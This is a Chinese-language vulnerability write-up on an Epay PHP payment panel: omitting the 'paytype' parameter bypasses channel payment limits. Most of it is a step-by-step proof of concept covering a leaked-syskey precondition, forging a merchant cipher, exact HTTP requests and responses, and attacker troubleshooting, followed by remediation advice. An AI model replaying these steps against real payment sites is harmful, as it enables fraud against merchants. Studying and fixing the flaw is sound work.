# Epay paypage/ajax.php：省略可选参数 paytype → 通道级 paymin/paymax 校验整段跳过

> 归类：校验门被「可选参数缺失」短路（业务逻辑）。不是注入、不是越权读取。
> 严重度：medium —— 通道级单笔限额可被绕过 3.3 倍并真实落库，但仍有 10000 元上限、且不等于能发起超限支付。

## 一句话结论

`paypage/ajax.php` 只在 `$paytype` 非空时才进入通道级限额校验块（:25-32）。`paytype` 只是页面隐藏域里的可选参数，请求体里**彻底不带该键**即可让整段校验被跳过：本实例在通道 `paymax=1500` 的前提下成功创建 **5000 元**待支付单（超 3.3 倍），返回 `code:0` + 19 位 `trade_no`，并经 `api.php?act=order` 签名读回确认 `money="5000.00"`、`status=0` 真实落 `pre_order`。

## 前置条件

1. 目标为彩虹易支付 / maajiko-Epay 系 PHP 面板，`/paypage/index.php` 与 `/paypage/ajax.php` 可达。
2. **已取得站点根密钥 syskey**（本族取法见 kb `epay-vendor-composer-php-version-header-syskey-disclosure`：任意 `require includes/common.php` 的匿名入口带请求头 `PHP-VERSION: 70200`，`Set-Cookie: PHPSESSID` 即回吐 32 位 syskey）。syskey 是唯一硬门槛：没有它算不出 merchant 密文，页面的 hidden `uid/token` 拿不到。
3. 已知一个真实商户 uid，且该商户对应通道已开通、并配了有限的 `paymin/paymax`（本实例通道 paymax=1500）。
4. 网络：`curl -sk --noproxy '*'` 直连，桌面 Chrome UA，串行 ≥3s。走 mitm 代理会 TLS EOF / 改写响应 = 假阴性。

## 步骤 0：离线算 merchant 密文（零发包）

```python
# 语义等价：merchant = authcode(str(uid), 'ENCODE', syskey)
merchant = authcode("<MCH_UID>", "ENCODE", "<SYS_KEY>")
```

密文含 `+` `/` `=`，作为 query 参数必须整体 URL-encode（`+` 不编码会被解成空格，解不出 uid）。
同一密文可重复使用，服务端不做一次性校验。

## 步骤 1：建立收款页会话，自取 uid/token（零 Cookie）

```http
GET /paypage/index.php?merchant=<MERCHANT_CIPHER>&type=alipay HTTP/2
Host: pay.<target>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
```

本实例观测：

```
HTTP/2 200 / 7451B
set-cookie: PHPSESSID=<REDACTED>; path=/; secure; HttpOnly; SameSite=Lax
<input type="hidden" name="uid"   id="uid"   value="1000">
<input type="hidden" name="token" id="token" value="<REDACTED 32 位>">
```

判据：页面正常渲染「向商户付款」并回填 hidden `uid/token` ⇒ 服务端接受了离线伪造的商户密文，`uid` 来自密文解出的商户身份而非登录态。`token` 与会话绑定，后续请求必须带同一个 cookie jar。

## 步骤 2：阴性对照（必做，别省）

```http
POST /paypage/ajax.php HTTP/2
Host: pay.<target>
Referer: https://pay.<target>/paypage/index.php
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<REDACTED>

uid=1000&money=99999.99&payer=&direct=0&remark=&token=<REDACTED>
（注意：请求体中**不带 paytype**）
```

```
HTTP/2 200 / 73B
{"code":-1,"msg":"最大支付金额是10000元"}
```

判读：这里出现的是 **10000 元**档文案（用户级 / 默认组 `pay_maxmoney`），而不是带 paytype 时的「当前支付通道最小支付金额是1500元」档 ⇒ 通道闸 :25-32 已被整体跳过，链上只剩另一道闸。**这一步是证明「跳过」而不是「参数写错」的关键**。

## 步骤 3：决定性阳性（1500 < money < 10000）

```http
POST /paypage/ajax.php HTTP/2
Host: pay.<target>
Referer: https://pay.<target>/paypage/index.php
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<REDACTED>

uid=1000&money=5000&payer=&direct=0&remark=&token=<REDACTED>
（同样不带 paytype）
```

```
HTTP/2 200 / 118B
{"code":0,"msg":"succ","trade_no":"<19 位>","direct":0,"url":"/cashier.php?trade_no=<19 位>"}
```

关键指纹：**返回的 url 是 `/cashier.php?trade_no=`，而不是带 paytype 时的 `/submit2.php?typeid=N&trade_no=`**。这说明走的是 :132-137 的 else 分支（无 paytype 路径），与本条机制自洽。

## 步骤 4：签名读回，坐实落库（零 Cookie）

```http
GET /api.php?act=order&trade_no=<19 位>&sign=<md5(syskey + trade_no + syskey)> HTTP/2
Host: pay.<target>
```

```
HTTP/2 200 / 306B
{"code":1,"msg":"succ","trade_no":"<19 位>","out_trade_no":"<19 位>","api_trade_no":null,
 "bill_trade_no":null,"type":false,"pid":1000,"addtime":"2026-11-13 08:59:57","endtime":null,
 "name":"在线收款","money":"5000.00","param":null,"buyer":"","status":0,"payurl":null}
```

`money="5000.00"` + `status=0` + `pid=<uid>` ⇒ 超限单真实 INSERT 进 `pre_order`，排除「返回 succ 但未写库」。

## 源码根因（同版树逐行）

| 行 | 内容 | 含义 |
|---|---|---|
| :11 | `$paytype=$_POST['paytype'];` | 无 isset 兜底，缺键即空值 |
| :25 | `if(!empty($paytype) && isset($_SESSION['paypage_typeid']) && isset($_SESSION['paypage_paymax']) && isset($_SESSION['paypage_paymin'])){` | 通道 `paymin`/`paymax` 双校验**全部**在这一 if 体内 |
| :25-32 | 通道级金额上下限判断 | `!empty($paytype)=false` ⇒ 整段跳过 |
| :34-39 | SELECT 不含 `gid` → `getGroupConfig(null)` → functions.php:1210 `WHERE gid=''` 空 → :1211 降级 `WHERE gid=0`（默认组） | 跳过后命中的是用户级/默认组限额 |
| :58-61 | INSERT 不含 `channel`/`subchannel` | 该单 `type=false`/channel=0，未绑通道 |
| :132-137 | 无 paytype 走 else | `url=/cashier.php?trade_no=...`（实测逐字吻合） |

文案错位陷阱（本族已知）：:27 的 paymin 分支输出「最大」、:30 的 paymax 分支输出「最小」，两个文案是反的。判读时不要按字面理解，按变量语义（`paymin` = 下限、`paymax` = 上限）读。

## 判据四件套（缺一不可）

1. **对照档**：不带 paytype 提交一个超 10000 的金额，回的是 10000 元档文案，**不是**通道 1500 元档文案 ⇒ 通道闸已不在链上。
2. **决定性**：落在 (通道 paymax, 用户级 pay_maxmoney) 区间内的金额（本实例 5000）返回 `code:0` + 19 位 `trade_no`。
3. **分支指纹**：响应 `url` 为 `/cashier.php?trade_no=`（无 paytype 的 else 分支），而非 `/submit2.php?typeid=N&trade_no=`。
4. **落库回读**：`api.php?act=order&trade_no=…&sign=md5(syskey+trade_no+syskey)` 返回的 `money` 与提交金额完全一致、`status=0`。

## 影响边界（如实，勿夸大）

- **已实证**：通道级单笔限额可被省略可选参数绕过，生成 3.3 倍超限的待支付单并真实落库、可经 `/cashier.php` 渲染；`pre_order` 中写入了超出通道风控上限的订单。
- **未实证**：**≠ 可发起超限支付**。下游 `submit2.php:64-70` 还有第二道「判断通道单笔支付限额」（`$order['money'] > $submitData['paymax']` → sysmsg），本轮按边界未访问 `submit2.php`，这道闸能否拦住仅为源码推断（inferred）。
- **上限仍存在**：用户级/默认组 `pay_maxmoney` 依然是 10000 元，不是无限额。
- **订单未绑通道**：INSERT 不含 channel ⇒ `type=false`；若下游要求已绑通道，可能另有门。
- 全程零付款，未访问 `submit2.php`/`cashier`/`pay`，未触发上游通道。

## 失败时的常见原因（按排查顺序）

1. **请求体里带了 paytype**（哪怕是从页面 hidden 域顺手复制的 `alipay`）→ 通道闸生效，回「当前支付通道最小支付金额是1500元」（该文案实为 paymax，变量对调）。
2. **金额越过用户级上限**（本实例 > 10000）→ 回「最大支付金额是10000元」，这是另一道闸，与本条无关，别误判成失败。
3. **没带 cookie jar** → `token` 是会话级，跨会话失配，建单不成功。
4. **merchant 未 URL-encode** → 解不出 uid，页面不下发 hidden `uid/token`。
5. **syskey 错** → 同上；先用同源码 `authcode()` 做 ENCODE→DECODE 往返自检。
6. **走平台代理** → TLS EOF 或响应被改写，全阴性假结论。
7. **只看 `code:0`** → 必须用 `api.php` 读回金额与 `status`，否则无法排除「返回成功未写库」。

## 与其他条目的关系

- `epay-paypage-ajax-zeroauth-order-create-fake-merchant-sessio`：**同一接口的另一缺陷**（`index.php` 不绑会话 + 0.01 元无起付额建单，归 unauthorized/critical）。本条是**可选参数缺失导致通道级限额门空转**，触发条件、源码位置、影响面都不同；该条里「通道 paymax=1500 是金额上限」的结论在本条被推翻——省略 paytype 就能走到 10000 元档。两条互为补充：先按那条拿到零凭据建单能力，再按本条决定金额天花板。
- `epay-vendor-composer-php-version-header-syskey-disclosure`：syskey 取法（本条前置）。
- 同族只读面（不是本条）：`paypage/success.php` 状态 oracle、`paypage/index.php?ucode=` 码牌 oracle、`api.php?act=order` 签名读回。

## 处置建议（给防守方）

- `:11` 改 `$paytype = $_POST['paytype'] ?? ''`；`:25` 去掉 `!empty($paytype)` 前置，把通道限额校验改为「只要订单最终会落某通道就必校验」，或对无 paytype 的建单直接拒绝。
- 修正 :27/:30 的文案错位，否则日志与告警会误判。
- 通道限额应在落库前按**订单实际将从属的通道**强制校验（含无通道时的默认拒绝），而不是按请求参数是否出现来开关。